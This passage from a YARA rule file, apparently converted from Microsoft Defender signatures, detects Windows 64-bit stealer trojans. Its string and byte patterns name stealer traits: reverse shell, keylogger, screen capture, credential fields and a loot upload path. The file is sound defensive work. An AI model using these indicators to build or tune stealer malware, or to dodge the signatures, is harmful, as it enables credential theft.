        threat_id = "2147980430"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "15"
        strings_accuracy = "High"
    strings:
        $x_5_1 = "main.clipMonitorStart" ascii //weight: 5
        $x_5_2 = "main.captureScreen" ascii //weight: 5
        $x_5_3 = "main.RunReverseShell" ascii //weight: 5
        $x_5_4 = "main.StartKeylogger" ascii //weight: 5
    condition:
        (filesize < 20MB) and
        (3 of ($x*))
}

rule Trojan_Win64_Stealer_CS_2147980889_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.CS!MTB"
        threat_id = "2147980889"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "5"
        strings_accuracy = "High"
    strings:
        $x_5_1 = {8d 0c c5 00 00 00 00 4c 89 d7 48 d3 ef 41 30 3c 03 48 ff c0 e9 5c}  //weight: 5, accuracy: High
        $x_5_2 = {8d 0c 07 44 0f b6 02 44 30 04 0b 83 c0 01 48 83 c2 01 44 39 c8 72}  //weight: 5, accuracy: High
    condition:
        (filesize < 20MB) and
        (1 of ($x*))
}

rule Trojan_Win64_Stealer_B_2147981612_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.B!AMTB"
        threat_id = "2147981612"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "AMTB: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "6"
        strings_accuracy = "High"
    strings:
        $x_2_1 = "Bankbaht555ody" ascii //weight: 2
        $x_1_2 = "broken promise" ascii //weight: 1
        $x_2_3 = "Blue Screen Crash" ascii //weight: 2
        $x_1_4 = "SELECT Name FROM Win32_USBHub" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_GY_2147981781_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.GY!MTB"
        threat_id = "2147981781"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "5"
        strings_accuracy = "Low"
    strings:
        $x_5_1 = {48 8b c2 83 e0 03 0f b6 44 05 ?? 30 04 11 48 ff c2 48 8b 45 e7 48 8b 4d df 48 2b c1 48 3b d0 72}  //weight: 5, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_AV_2147982143_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.AV!MTB"
        threat_id = "2147982143"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "10"
        strings_accuracy = "Low"
    strings:
        $x_10_1 = {41 30 0c 10 c1 c9 08 69 c2 ?? ?? ?? ?? 33 c8 48 ff c2 48 8b 45 ?? 4c 8b 45 ?? 49 2b c0 48 3b d0 72}  //weight: 10, accuracy: Low
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_D_2147983542_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.D!AMTB"
        threat_id = "2147983542"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "AMTB: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR_EXT"
        threshold = "6"
        strings_accuracy = "High"
    strings:
        $x_1_1 = "X-Ghost-Enroll" ascii //weight: 1
        $x_1_2 = "Local\\Ghost_" ascii //weight: 1
        $x_1_3 = "/api/v1/loot" ascii //weight: 1
        $x_1_4 = "\\gcache\\k.bin" ascii //weight: 1
        $x_1_5 = "\\gcache\\crash.log" ascii //weight: 1
        $x_1_6 = "cadence.txt" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

rule Trojan_Win64_Stealer_AAF_2147983575_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.AAF!AMTB"
        threat_id = "2147983575"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "AMTB: an internal category used to refer to some threats"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "13"
        strings_accuracy = "High"
    strings:
        $x_10_1 = "\\jdk8u321\\2141\\build\\windows-amd64\\jdk\\objs\\keytool_objs\\keytool.pdb" ascii //weight: 10
        $x_10_2 = "\\jdk8u321\\2141\\build\\windows-amd64\\jdk\\objs\\tnameserv_objs\\tnameserv.pdb" ascii //weight: 10
        $x_10_3 = "\\jdk8u321\\2141\\build\\windows-amd64\\jdk\\objs\\java-rmi_objs\\java-rmi.pdb" ascii //weight: 10
        $x_10_4 = "\\jdk8u321\\2141\\build\\windows-amd64\\jdk\\objs\\jjs_objs\\jjs.pdb" ascii //weight: 10
        $x_1_5 = "<!-- Identify the application security requirements. -->" ascii //weight: 1
        $x_1_6 = "<!-- Indicate this JDK version is Windows 7 compatible -->" ascii //weight: 1
        $x_1_7 = "register_thread_local_exe_atexit_callback" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (
            ((1 of ($x_10_*) and 3 of ($x_1_*))) or
            ((2 of ($x_10_*))) or
            (all of ($x*))
        )
}

rule Trojan_Win64_Stealer_BF_2147983858_0
{
    meta:
        author = "defender2yara"
        detection_name = "Trojan:Win64/Stealer.BF!MTB"
        threat_id = "2147983858"
        type = "Trojan"
        platform = "Win64: Windows 64-bit platform"
        family = "Stealer"
        severity = "Critical"
        info = "MTB: Microsoft Threat Behavior"
        signature_type = "SIGNATURE_TYPE_PEHSTR"
        threshold = "23"
        strings_accuracy = "High"
    strings:
        $x_5_1 = "encryptedUsername" ascii //weight: 5
        $x_5_2 = "encryptedPassword" ascii //weight: 5
        $x_10_3 = "Content-Disposition: form-data; name=\"payload_json" ascii //weight: 10
        $x_1_4 = "upload.bin" ascii //weight: 1
        $x_1_5 = "screenshot failed" ascii //weight: 1
        $x_1_6 = "persisted" ascii //weight: 1
    condition:
        (filesize < 20MB) and
        (all of ($x*))
}

